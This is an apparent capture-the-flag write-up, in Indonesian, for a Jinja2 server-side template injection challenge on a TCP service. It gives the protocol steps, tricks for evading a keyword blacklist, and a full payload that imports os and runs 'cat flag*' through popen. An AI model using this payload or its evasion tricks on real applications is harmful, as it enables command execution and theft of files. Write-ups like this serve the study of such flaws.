# Intended Solve - SSTI Sahur Blackbox

## Ringkas

- Service hanya expose socket TCP (`nc host 835`) dengan prompt `>>`.
- Command valid harus mengikuti urutan protokol.
- Input template dibatasi blacklist substring/char sederhana.
- Sink rentan ada di render Jinja2 langsung.

## Jalur Solve

1. Login:
   - `AUTH guest:guest`
2. Aktifkan mode:
   - `MODE J2`
3. Rakit payload Jinja2:
   - encode base64
   - split per 32 karakter
   - kirim `PUSH 0001:...:crc`
4. Kunci sesi:
   - `LOCK <sha256(concat_all_chunk_b64)>`
5. Eksekusi:
   - `RENDER`

## Bypass Blacklist

- `__` diganti jadi `\x5f\x5f`
- kata terlarang dipecah:
  - `'im''port'`
  - `'o''s'`
  - `'c''at'`
  - `'fl''ag'`
  - `'re''ad'`
- akses tanpa titik:
  - `obj|attr('name')`

## Payload Inti

```jinja2
{{cycler|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')|attr('get')('\x5f\x5fbuiltins\x5f\x5f')|attr('get')('\x5f\x5fim''port\x5f\x5f')('o''s')|attr('po''pen')('c''at fl''ag*')|attr('re''ad')()}}
```

Output expected:

```text
RAMADHANCTF{congrats_kamu_menang_melawan_blacklist_anak_magang}
```
